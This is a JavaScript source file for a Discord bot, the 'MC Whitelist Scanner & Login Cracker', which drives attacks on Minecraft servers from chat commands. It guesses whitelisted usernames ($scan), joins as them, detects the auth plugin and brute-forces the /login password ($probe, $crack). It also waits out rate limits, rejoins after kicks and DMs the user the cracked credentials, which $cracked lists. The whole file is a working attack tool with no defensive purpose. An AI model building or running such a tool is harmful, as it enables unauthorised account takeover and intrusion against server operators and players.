// ─── index.js ─────────────────────────────────────────────────────────────────
// MC Whitelist Scanner & Login Cracker — Prefix Bot ($)
// Commands: $help $scan $probe $crack $stop $status $history $cracked

require('dotenv').config();

const {
  Client,
  GatewayIntentBits,
  EmbedBuilder,
  Colors,
  Partials,
} = require('discord.js');

const { generateNames }                           = require('./nameGen');
const { ScanSession, LoginSession, ProbeSession } = require('./mcEngine');
const { logSession, getUserHistory, getCracked }  = require('./logger');

const PREFIX = '$';

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.DirectMessages,
    GatewayIntentBits.MessageContent,
  ],
  partials: [Partials.Channel],
});

// userId → { type, session, meta, startMs }
const activeSessions = new Map();

// ─── Embed helpers ────────────────────────────────────────────────────────────
const E = (color, title, desc) =>
  new EmbedBuilder().setColor(color).setTitle(title).setDescription(desc || null).setTimestamp();

function bar(pct, len = 14) {
  const f = Math.round((pct / 100) * len);
  return '█'.repeat(f) + '░'.repeat(len - f);
}
function elapsedStr(startMs) {
  const s = Math.floor((Date.now() - startMs) / 1000);
  if (s < 60)   return `${s}s`;
  if (s < 3600) return `${Math.floor(s / 60)}m ${s % 60}s`;
  return `${Math.floor(s / 3600)}h ${Math.floor((s % 3600) / 60)}m`;
}
async function dm(userId, ...embeds) {
  try {
    const user = await client.users.fetch(userId);
    for (const e of embeds) await user.send({ embeds: [e] }).catch(() => {});
  } catch (_) {}
}
function makeUpdater(msg, host) {
  let last = 0;
  return (checked, total, current) => {
    if (Date.now() - last < 3000) return;
    last = Date.now();
    const pct = Math.floor((checked / total) * 100);
    msg.edit({ embeds: [
      new EmbedBuilder().setColor(Colors.Yellow).setTitle('⏳ Scanning…')
        .addFields(
          { name: '📡 Server',   value: `\`${host}\``,           inline: true },
          { name: '🔤 Trying',   value: `\`${current}\``,        inline: true },
          { name: '📊 Progress', value: `${bar(pct)} ${pct}%`,   inline: false },
          { name: '✅ Checked',  value: `${checked} / ${total}`, inline: true },
        ).setTimestamp()
    ]}).catch(() => {});
  };
}

// ─── Argument parser ──────────────────────────────────────────────────────────
// Parses: $cmd --flag value positional
function parseArgs(content) {
  const tokens = content.trim().split(/\s+/);
  const flags = {};
  const pos = [];
  let i = 0;
  while (i < tokens.length) {
    if (tokens[i].startsWith('--')) {
      const key = tokens[i].slice(2);
      const val = tokens[i + 1] && !tokens[i + 1].startsWith('--') ? tokens[i + 1] : true;
      flags[key] = val;
      i += val === true ? 1 : 2;
    } else {
      pos.push(tokens[i]);
      i++;
    }
  }
  return { flags, pos };
}

// ─── Reply helper (sends embed, returns message for editing) ──────────────────
async function reply(msg, embed) {
  return msg.channel.send({ embeds: [embed] });
}

// ═══════════════════════════════════════════════════════════════
// $help
// ═══════════════════════════════════════════════════════════════
async function cmdHelp(msg) {
  const embed = new EmbedBuilder()
    .setColor(Colors.Blue)
    .setTitle('📖 MC Scanner Bot — Command Help')
    .setDescription(`All commands use the **\`${PREFIX}\`** prefix.`)
    .addFields(
      {
        name: '🔍 `$scan <server> <prefix> [port] [limit]`',
        value: [
          'Scan a MC server for whitelisted names matching a prefix.',
          'After a hit, automatically cracks `/login`.',
          '```',
          '$scan play.example.com Steve',
          '$scan play.example.com s 25565 300',
          '```',
          '`server` — IP or hostname',
          '`prefix` — name prefix to generate variants from (e.g. `Steve`, `s`, `xX`)',
          '`port`   — optional, default `25565`',
          '`limit`  — max names to try, default `200`, max `500`',
        ].join('\n'),
      },
      {
        name: '🎯 `$probe <server> <username> [port] [--silent]`',
        value: [
          'Join with a **specific username** and auto-crack `/login`.',
          'Detects auth plugin, adapts strategy, auto-rejoins on kick.',
          '```',
          '$probe play.example.com Steve',
          '$probe play.example.com Steve 25565 --silent',
          '```',
          '`--silent` — only DM results, no channel updates',
        ].join('\n'),
      },
      {
        name: '🔑 `$crack <server> <username> [port]`',
        value: [
          'Skip whitelist check — directly crack `/login` for a known username.',
          '```',
          '$crack play.example.com Steve',
          '$crack play.example.com Steve 19132',
          '```',
        ].join('\n'),
      },
      {
        name: '🛑 `$stop`',
        value: 'Cancel your current active scan/probe/crack session.\n```\n$stop\n```',
      },
      {
        name: '📊 `$status`',
        value: 'Check what your current session is doing and how long it\'s been running.\n```\n$status\n```',
      },
      {
        name: '📜 `$history [limit]`',
        value: [
          'View your recent session history.',
          '```',
          '$history',
          '$history 10',
          '```',
          '`limit` — entries to show, default `5`, max `15`',
        ].join('\n'),
      },
      {
        name: '🏆 `$cracked`',
        value: 'List all your successfully cracked credentials.\n```\n$cracked\n```',
      },
    )
    .setFooter({ text: `Prefix: ${PREFIX}  •  Results are DM'd to you  •  One session per user` })
    .setTimestamp();

  await reply(msg, embed);
}

// ═══════════════════════════════════════════════════════════════
// $scan
// ═══════════════════════════════════════════════════════════════
async function cmdScan(msg, args) {
  const userId = msg.author.id;
  const { pos } = parseArgs(args);
  // pos[0]=server, pos[1]=prefix, pos[2]=port, pos[3]=limit
  if (!pos[0] || !pos[1]) {
    return reply(msg, E(Colors.Red, '❌ Usage', '`$scan <server> <prefix> [port] [limit]`\nExample: `$scan play.example.com Steve`'));
  }

  if (activeSessions.has(userId)) {
    return reply(msg, E(Colors.Red, '❌ Active Session', 'You already have a session running. Use `$stop` first.'));
  }

  const host   = pos[0].trim();
  const prefix = pos[1].trim();
  const port   = parseInt(pos[2]) || 25565;
  const limit  = Math.min(parseInt(pos[3]) || 200, 500);
  const names  = generateNames(prefix, limit);
  const startMs = Date.now();

  const sent = await reply(msg, new EmbedBuilder().setColor(Colors.Blue).setTitle('🔍 Whitelist Scan Started')
    .addFields(
      { name: '🌐 Server',       value: `\`${host}:${port}\``,    inline: true },
      { name: '🔤 Prefix',       value: `\`${prefix}\``,          inline: true },
      { name: '📋 Names to Try', value: names.length.toString(),  inline: true },
    )
    .setFooter({ text: `Use $stop to cancel. You'll be DM'd on any hit.` })
    .setTimestamp());

  const updateProgress = makeUpdater(sent, host);

  const session = new ScanSession(host, port, names, {
    onProgress: updateProgress,
    onWhitelisted: async (username, bot) => {
      const hitEmbed = new EmbedBuilder().setColor(Colors.Green).setTitle('✅ Whitelisted Name Found!')
        .setDescription(`**\`${username}\`** is whitelisted on \`${host}:${port}\`!`)
        .addFields(
          { name: '👤 Username', value: `\`${username}\``,     inline: true },
          { name: '🌐 Server',   value: `\`${host}:${port}\``, inline: true },
        ).setFooter({ text: 'Starting /login crack…' }).setTimestamp();
      await sent.edit({ embeds: [hitEmbed] });
      await dm(userId, hitEmbed);

      const loginSess = new LoginSession(host, port, username, {
        onLoginAttempt: async (n, pw, outcome) => {
          if (n % 5 === 0 || outcome === 'success') {
            const icon = outcome === 'success' ? '✅' : outcome === 'fail' ? '❌' : '❓';
            await dm(userId, new EmbedBuilder()
              .setColor(outcome === 'success' ? Colors.Green : Colors.Orange)
              .setTitle(`${icon} Login Attempt #${n}`)
              .addFields(
                { name: '👤 User',   value: `\`${username}\``, inline: true },
                { name: '🔑 Pass',   value: `\`${pw}\``,       inline: true },
                { name: '📝 Result', value: outcome,            inline: true },
              ).setTimestamp());
          }
        },
        onPluginDetect: async (name) => { await dm(userId, E(Colors.Blurple, '🔌 Plugin Detected', `**${name}** — adapting strategy.`)); },
        onNeedRegister: async ()     => { await dm(userId, E(Colors.Yellow,  '📝 Registration Needed', 'Auto-registering first.')); },
        onThrottled:    async (ms)   => { await dm(userId, E(Colors.Yellow,  '⏸️ Throttled', `Waiting ${Math.round(ms/1000)}s…`)); },
        onLoginSuccess: async (pw, plugin, attempts) => {
          const e = new EmbedBuilder().setColor(Colors.Gold).setTitle('🏆 Login Cracked!')
            .setDescription(`Logged in as **\`${username}\`**!`)
            .addFields(
              { name: '🔑 Password', value: `\`${pw}\``,          inline: false },
              { name: '🔌 Plugin',   value: plugin || 'Unknown',   inline: true },
              { name: '🔢 Attempts', value: attempts.toString(),   inline: true },
              { name: '⏱️ Time',     value: elapsedStr(startMs),   inline: true },
            ).setTimestamp();
          await sent.edit({ embeds: [e] });
          await dm(userId, e);
          logSession({ userId, type: 'scan', host, port, username, password: pw, outcome: 'success', attempts, durationMs: Date.now() - startMs });
          activeSessions.delete(userId);
        },
        onKick: async (reason, trials) => {
          await dm(userId, new EmbedBuilder().setColor(Colors.Red).setTitle('⚡ Kicked! Rejoining…')
            .addFields(
              { name: '💢 Reason', value: reason || 'N/A',   inline: true },
              { name: '🔢 Tried',  value: trials.toString(), inline: true },
            ).setTimestamp());
        },
        onRejoin: async () => { await dm(userId, E(Colors.Blue, '🔄 Rejoined', `Back on \`${host}\`, continuing…`)); },
        onLoginExhausted: async (attempts) => {
          await sent.edit({ embeds: [E(Colors.Orange, '⚠️ Passwords Exhausted', `Tried all passwords for \`${username}\` — ${attempts} attempts. No match.`)] });
          logSession({ userId, type: 'scan', host, port, username, outcome: 'exhausted', attempts, durationMs: Date.now() - startMs });
          activeSessions.delete(userId);
        },
        onLoginFailed: async (m) => {
          await sent.edit({ embeds: [E(Colors.Red, '❌ Login Failed', m)] });
          activeSessions.delete(userId);
        },
      });
      activeSessions.set(userId, { type: 'crack', session: loginSess, meta: { host, port, username }, startMs });
      loginSess.run(bot).catch(console.error);
    },
    onDone: async (stats) => {
      await sent.edit({ embeds: [E(Colors.Grey, '🏁 Scan Complete — No Hits',
        `Checked **${stats.checked}** names for prefix \`${prefix}\` on \`${host}:${port}\`. None whitelisted.\n⏱️ ${elapsedStr(startMs)}`)] });
      await dm(userId, E(Colors.Grey, '🏁 Scan Done', `No whitelisted names found for \`${prefix}\` on \`${host}:${port}\`.`));
      logSession({ userId, type: 'scan', host, port, prefix, outcome: 'fail', attempts: stats.checked, durationMs: Date.now() - startMs });
      activeSessions.delete(userId);
    },
    onError: async (m) => {
      await sent.edit({ embeds: [E(Colors.Red, '❌ Error', m)] });
      activeSessions.delete(userId);
    },
  });

  activeSessions.set(userId, { type: 'scan', session, meta: { host, port, prefix, total: names.length }, startMs });
  session.run().catch(async (err) => {
    console.error(err);
    await sent.edit({ embeds: [E(Colors.Red, '❌ Crashed', err.message)] });
    activeSessions.delete(userId);
  });
}

// ═══════════════════════════════════════════════════════════════
// $probe
// ═══════════════════════════════════════════════════════════════
async function cmdProbe(msg, args) {
  const userId = msg.author.id;
  const { pos, flags } = parseArgs(args);

  if (!pos[0] || !pos[1]) {
    return reply(msg, E(Colors.Red, '❌ Usage', '`$probe <server> <username> [port] [--silent]`\nExample: `$probe play.example.com Steve`'));
  }

  if (activeSessions.has(userId)) {
    return reply(msg, E(Colors.Red, '❌ Active Session', 'Use `$stop` first.'));
  }

  const host     = pos[0].trim();
  const username = pos[1].trim();
  const port     = parseInt(pos[2]) || 25565;
  const silent   = 'silent' in flags;
  const startMs  = Date.now();

  if (!/^[a-zA-Z0-9_]{3,16}$/.test(username)) {
    return reply(msg, E(Colors.Red, '❌ Invalid Username', 'Usernames must be 3–16 chars: letters, numbers, underscores only.'));
  }

  const sent = await reply(msg, new EmbedBuilder().setColor(Colors.Blue).setTitle('🎯 Probe Started')
    .setDescription(`Probing **\`${username}\`** on \`${host}:${port}\``)
    .addFields(
      { name: '👤 Username', value: `\`${username}\``,     inline: true },
      { name: '🌐 Server',   value: `\`${host}:${port}\``, inline: true },
      { name: '🔇 Silent',   value: silent ? 'Yes' : 'No', inline: true },
    ).setFooter({ text: 'Step 1/3: Connecting…' }).setTimestamp());

  const edit = silent ? () => {} : (embed) => sent.edit({ embeds: [embed] }).catch(() => {});

  const probeSession = new ProbeSession(host, port, username, {
    onStep: async (step, m) => {
      const icons = { join: '🔌', kicked_nowhitelist: '⚡' };
      edit(E(Colors.Blue, `${icons[step] || '⚙️'} Connecting`, m));
    },
    onJoined: async (uname) => {
      edit(new EmbedBuilder().setColor(Colors.Green).setTitle('✅ Connected! Cracking /login…')
        .addFields(
          { name: '👤 Username', value: `\`${uname}\``,       inline: true },
          { name: '🌐 Server',   value: `\`${host}:${port}\``, inline: true },
        ).setFooter({ text: 'Step 2/3: Detecting auth plugin…' }).setTimestamp());
    },
    onPluginDetect: async (pluginName) => {
      const e = E(Colors.Blurple, '🔌 Auth Plugin Detected', `Detected **${pluginName}** — adapting login strategy.\nStep 3/3: Cracking password…`);
      edit(e); if (!silent) await dm(userId, e);
    },
    onNeedRegister: async () => {
      const e = E(Colors.Yellow, '📝 Registration Required', 'Server requires `/register` — auto-registering.');
      edit(e); await dm(userId, e);
    },
    onThrottled: async (ms) => {
      const e = E(Colors.Yellow, '⏸️ Rate Limited', `Waiting **${Math.round(ms / 1000)}s** before continuing.`);
      edit(e); await dm(userId, e);
    },
    onAttempt: async (attempt, total, pw, outcome) => {
      if (attempt % 10 === 0) {
        const pct = Math.floor((attempt / total) * 100);
        edit(new EmbedBuilder().setColor(Colors.Yellow).setTitle('🔑 Cracking /login…')
          .addFields(
            { name: '👤 Username',  value: `\`${username}\``,       inline: true },
            { name: '🔑 Trying',   value: `\`${pw}\``,              inline: true },
            { name: '📊 Progress', value: `${bar(pct)} ${pct}%`,    inline: false },
            { name: '🔢 Attempts', value: `${attempt} / ${total}`,  inline: true },
            { name: '⏱️ Elapsed',  value: elapsedStr(startMs),      inline: true },
          ).setTimestamp());
      }
      if (!silent && attempt % 15 === 0) {
        const icon = outcome === 'success' ? '✅' : outcome === 'fail' ? '❌' : '❓';
        await dm(userId, new EmbedBuilder().setColor(Colors.Orange).setTitle(`${icon} Attempt #${attempt}`)
          .addFields({ name: '🔑 Password', value: `\`${pw}\``, inline: true }, { name: '📝 Outcome', value: outcome, inline: true }).setTimestamp());
      }
    },
    onKick: async (reason, trials) => {
      const e = new EmbedBuilder().setColor(Colors.Red).setTitle('⚡ Kicked — Auto-rejoining…')
        .addFields(
          { name: '👤 Username', value: `\`${username}\``, inline: true },
          { name: '💢 Reason',   value: reason || 'N/A',   inline: true },
          { name: '🔢 Tried',   value: trials.toString(),  inline: true },
        ).setFooter({ text: `Waiting before rejoin…` }).setTimestamp();
      edit(e); await dm(userId, e);
    },
    onRejoin: async () => {
      const e = E(Colors.Blue, '🔄 Rejoined!', `Back on \`${host}:${port}\` as \`${username}\` — continuing crack…`);
      edit(e); await dm(userId, e);
    },
    onSuccess: async ({ username: u, host: h, port: p, password, plugin, attempts, elapsedSec }) => {
      const e = new EmbedBuilder().setColor(Colors.Gold).setTitle('🏆 /login Cracked!')
        .setDescription(`Successfully authenticated as **\`${u}\`** on \`${h}:${p}\`!`)
        .addFields(
          { name: '👤 Username',  value: `\`${u}\``,         inline: true },
          { name: '🌐 Server',    value: `\`${h}:${p}\``,    inline: true },
          { name: '🔑 Password',  value: `\`${password}\``,  inline: false },
          { name: '🔌 Plugin',    value: plugin,              inline: true },
          { name: '🔢 Attempts',  value: attempts.toString(), inline: true },
          { name: '⏱️ Time',      value: `${elapsedSec}s`,   inline: true },
        ).setFooter({ text: '✅ Probe complete' }).setTimestamp();
      edit(e); await dm(userId, e);
      logSession({ userId, type: 'probe', host: h, port: p, username: u, password, outcome: 'success', attempts, durationMs: elapsedSec * 1000 });
      activeSessions.delete(userId);
    },
    onExhausted: async ({ username: u, host: h, port: p, plugin, attempts, elapsedSec }) => {
      const e = new EmbedBuilder().setColor(Colors.Orange).setTitle('⚠️ All Passwords Exhausted')
        .setDescription(`Tried every password for \`${u}\` on \`${h}:${p}\` — no match found.`)
        .addFields(
          { name: '🔌 Plugin',   value: plugin,              inline: true },
          { name: '🔢 Attempts', value: attempts.toString(), inline: true },
          { name: '⏱️ Time',     value: `${elapsedSec}s`,   inline: true },
        ).setFooter({ text: 'Try adding more passwords to passwords.js' }).setTimestamp();
      edit(e); await dm(userId, e);
      logSession({ userId, type: 'probe', host: h, port: p, username: u, outcome: 'exhausted', attempts, durationMs: elapsedSec * 1000 });
      activeSessions.delete(userId);
    },
    onFailed: async (reason, m) => {
      const icons = { not_whitelisted: '🚫', timeout: '⏰', error: '❌', kick_on_join: '⚡', rejoin_failed: '🔄' };
      const e = E(Colors.Red, `${icons[reason] || '❌'} Probe Failed`, m);
      edit(e); await dm(userId, e);
      logSession({ userId, type: 'probe', host, port, username, outcome: reason, attempts: 0, durationMs: Date.now() - startMs });
      activeSessions.delete(userId);
    },
  });

  activeSessions.set(userId, { type: 'probe', session: probeSession, meta: { host, port, username, silent }, startMs });
  probeSession.run().catch(async (err) => {
    console.error('Probe crash:', err);
    await sent.edit({ embeds: [E(Colors.Red, '❌ Probe Crashed', err.message)] });
    activeSessions.delete(userId);
  });
}

// ═══════════════════════════════════════════════════════════════
// $crack
// ═══════════════════════════════════════════════════════════════
async function cmdCrack(msg, args) {
  const userId = msg.author.id;
  const { pos } = parseArgs(args);

  if (!pos[0] || !pos[1]) {
    return reply(msg, E(Colors.Red, '❌ Usage', '`$crack <server> <username> [port]`\nExample: `$crack play.example.com Steve`'));
  }
  if (activeSessions.has(userId)) {
    return reply(msg, E(Colors.Red, '❌ Active Session', 'Use `$stop` first.'));
  }

  const host     = pos[0].trim();
  const username = pos[1].trim();
  const port     = parseInt(pos[2]) || 25565;
  const startMs  = Date.now();

  const sent = await reply(msg, E(Colors.Blue, '🔑 Starting Login Crack',
    `Joining \`${host}:${port}\` as \`${username}\` and cracking \`/login\`…`));

  const { tryJoin } = require('./mcEngine');
  const joinResult  = await tryJoin(host, port, username);

  if (joinResult.status !== 'whitelisted') {
    return sent.edit({ embeds: [E(Colors.Red, '❌ Could Not Join',
      `\`${username}\` couldn't join \`${host}:${port}\`.\nStatus: \`${joinResult.status}\`\n${joinResult.message ?? joinResult.reason ?? ''}`)] });
  }

  await sent.edit({ embeds: [E(Colors.Green, '✅ Joined! Cracking /login…',
    `Connected as \`${username}\`. Brute-forcing the password now.`)] });

  const loginSession = new LoginSession(host, port, username, {
    onLoginAttempt: async (n, pw, outcome) => {
      if (n % 5 === 0 || outcome === 'success') {
        const icon = outcome === 'success' ? '✅' : outcome === 'fail' ? '❌' : '❓';
        await dm(userId, new EmbedBuilder()
          .setColor(outcome === 'success' ? Colors.Green : Colors.Orange)
          .setTitle(`${icon} Attempt #${n}`)
          .addFields(
            { name: '👤 User',   value: `\`${username}\``, inline: true },
            { name: '🔑 Pass',   value: `\`${pw}\``,       inline: true },
            { name: '📝 Result', value: outcome,            inline: true },
          ).setTimestamp());
      }
    },
    onPluginDetect: async (name) => { await dm(userId, E(Colors.Blurple, '🔌 Plugin Detected', name)); },
    onNeedRegister: async ()     => { await dm(userId, E(Colors.Yellow,  '📝 Registration Needed', 'Attempting /register first.')); },
    onThrottled:    async (ms)   => { await dm(userId, E(Colors.Yellow,  '⏸️ Throttled', `Waiting ${Math.round(ms / 1000)}s…`)); },
    onLoginSuccess: async (pw, plugin, attempts) => {
      const e = new EmbedBuilder().setColor(Colors.Gold).setTitle('🏆 Login Cracked!').setDescription(`Authenticated as **\`${username}\`**!`)
        .addFields(
          { name: '🔑 Password', value: `\`${pw}\``,          inline: false },
          { name: '🔌 Plugin',   value: plugin,                inline: true },
          { name: '🔢 Attempts', value: attempts.toString(),   inline: true },
          { name: '⏱️ Time',     value: elapsedStr(startMs),   inline: true },
        ).setTimestamp();
      await sent.edit({ embeds: [e] }); await dm(userId, e);
      logSession({ userId, type: 'crack', host, port, username, password: pw, outcome: 'success', attempts, durationMs: Date.now() - startMs });
      activeSessions.delete(userId);
    },
    onKick: async (reason, trials) => {
      await dm(userId, new EmbedBuilder().setColor(Colors.Red).setTitle('⚡ Kicked! Rejoining…')
        .addFields({ name: '💢 Reason', value: reason || 'N/A', inline: true }, { name: '🔢 Tried', value: trials.toString(), inline: true })
        .setTimestamp());
    },
    onRejoin:         async ()         => { await dm(userId, E(Colors.Blue,   '🔄 Rejoined',             `Back on \`${host}\`, continuing…`)); },
    onLoginExhausted: async (attempts) => {
      await sent.edit({ embeds: [E(Colors.Orange, '⚠️ All Passwords Tried',
        `No match for \`${username}\` after **${attempts}** attempts.\n⏱️ ${elapsedStr(startMs)}`)] });
      logSession({ userId, type: 'crack', host, port, username, outcome: 'exhausted', attempts, durationMs: Date.now() - startMs });
      activeSessions.delete(userId);
    },
    onLoginFailed: async (m) => {
      await sent.edit({ embeds: [E(Colors.Red, '❌ Login Failed', m)] });
      activeSessions.delete(userId);
    },
  });

  activeSessions.set(userId, { type: 'crack', session: loginSession, meta: { host, port, username }, startMs });
  loginSession.run(joinResult.bot).catch(console.error);
}

// ═══════════════════════════════════════════════════════════════
// $stop  $status  $history  $cracked
// ═══════════════════════════════════════════════════════════════
async function cmdStop(msg) {
  const userId = msg.author.id;
  const active = activeSessions.get(userId);
  if (!active) return reply(msg, E(Colors.Grey, '⚠️ Nothing to Stop', 'You have no active session.'));
  active.session.stop();
  activeSessions.delete(userId);
  return reply(msg, E(Colors.Red, '🛑 Session Stopped',
    `Your **${active.type}** session was cancelled.\n⏱️ Ran for: ${elapsedStr(active.startMs)}`));
}

async function cmdStatus(msg) {
  const userId = msg.author.id;
  const active = activeSessions.get(userId);
  if (!active) return reply(msg, E(Colors.Grey, '📊 No Active Session', 'Start one with `$scan`, `$probe`, or `$crack`.'));
  const { type, meta, startMs } = active;
  const embed = new EmbedBuilder().setColor(Colors.Blue).setTitle('📊 Active Session')
    .addFields(
      { name: '🔧 Type',    value: type,                              inline: true },
      { name: '🌐 Server',  value: `\`${meta.host}:${meta.port}\``,  inline: true },
      { name: '⏱️ Running', value: elapsedStr(startMs),              inline: true },
    );
  if (type === 'scan')                       embed.addFields({ name: '🔤 Prefix',   value: `\`${meta.prefix}\``,   inline: true });
  if (type === 'crack' || type === 'probe')  embed.addFields({ name: '👤 Username', value: `\`${meta.username}\``, inline: true });
  return reply(msg, embed);
}

async function cmdHistory(msg, args) {
  const userId = msg.author.id;
  const { pos } = parseArgs(args);
  const limit   = Math.min(parseInt(pos[0]) || 5, 15);
  const entries = getUserHistory(userId, limit);
  if (!entries.length) return reply(msg, E(Colors.Grey, '📜 No History', 'No past sessions logged yet.'));
  const icon = (o) => o === 'success' ? '✅' : o === 'exhausted' ? '⚠️' : o === 'cancelled' ? '🛑' : o === 'not_whitelisted' ? '🚫' : '❌';
  const lines = entries.map((e, i) => {
    const date   = new Date(e.timestamp).toLocaleString('en-US', { month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit' });
    const target = e.username ? `\`${e.username}\`` : `prefix:\`${e.prefix}\``;
    const dur    = e.durationMs ? `${Math.round(e.durationMs / 1000)}s` : '?';
    return `**${i + 1}.** ${icon(e.outcome)} \`${e.type}\` — ${target} → \`${e.host}:${e.port}\` | ${e.attempts} attempts | ${dur} | ${date}`;
  });
  return reply(msg, new EmbedBuilder().setColor(Colors.Blue)
    .setTitle(`📜 Session History (last ${entries.length})`)
    .setDescription(lines.join('\n')).setTimestamp());
}

async function cmdCracked(msg) {
  const userId  = msg.author.id;
  const results = getCracked(userId);
  if (!results.length) return reply(msg, E(Colors.Grey, '🔑 No Cracked Credentials', 'No successful cracks logged yet.'));
  const lines = results.map((e, i) => {
    const date = new Date(e.timestamp).toLocaleString('en-US', { month: 'short', day: 'numeric' });
    return `**${i + 1}.** \`${e.username}\` → \`${e.password}\` on \`${e.host}:${e.port}\` — ${date}`;
  });
  return reply(msg, new EmbedBuilder().setColor(Colors.Gold)
    .setTitle(`🏆 Cracked Credentials (${results.length})`)
    .setDescription(lines.join('\n'))
    .setFooter({ text: 'Stored locally in logs/sessions.json' }).setTimestamp());
}

// ─── Command Router ───────────────────────────────────────────────────────────
const COMMANDS = {
  help:    (msg)       => cmdHelp(msg),
  scan:    (msg, args) => cmdScan(msg, args),
  probe:   (msg, args) => cmdProbe(msg, args),
  crack:   (msg, args) => cmdCrack(msg, args),
  stop:    (msg)       => cmdStop(msg),
  status:  (msg)       => cmdStatus(msg),
  history: (msg, args) => cmdHistory(msg, args),
  cracked: (msg)       => cmdCracked(msg),
};

// ─── Events ───────────────────────────────────────────────────────────────────
client.once('ready', () => {
  console.log(`✅ ${client.user.tag} online`);
  client.user.setActivity(`${PREFIX}help | MC Scanner`, { type: 3 });
});

client.on('messageCreate', async (msg) => {
  // Ignore bots and messages that don't start with prefix
  if (msg.author.bot)                  return;
  if (!msg.content.startsWith(PREFIX)) return;

  // Parse command name and rest of message
  const withoutPrefix = msg.content.slice(PREFIX.length).trim();
  const spaceIdx      = withoutPrefix.indexOf(' ');
  const cmdName       = (spaceIdx === -1 ? withoutPrefix : withoutPrefix.slice(0, spaceIdx)).toLowerCase();
  const args          = spaceIdx === -1 ? '' : withoutPrefix.slice(spaceIdx + 1).trim();

  const handler = COMMANDS[cmdName];
  if (!handler) {
    // Unknown command — show short hint
    return msg.channel.send({ embeds: [
      E(Colors.Red, '❓ Unknown Command', `Use \`${PREFIX}help\` to see all available commands.`)
    ]});
  }

  try {
    await handler(msg, args);
  } catch (err) {
    console.error(`Error in ${PREFIX}${cmdName}:`, err);
    msg.channel.send({ embeds: [E(Colors.Red, '❌ Unexpected Error', err.message)] }).catch(() => {});
  }
});

// ─── Boot ─────────────────────────────────────────────────────────────────────
if (!process.env.DISCORD_TOKEN) {
  console.error('❌ DISCORD_TOKEN not set in .env');
  process.exit(1);
}
client.login(process.env.DISCORD_TOKEN);
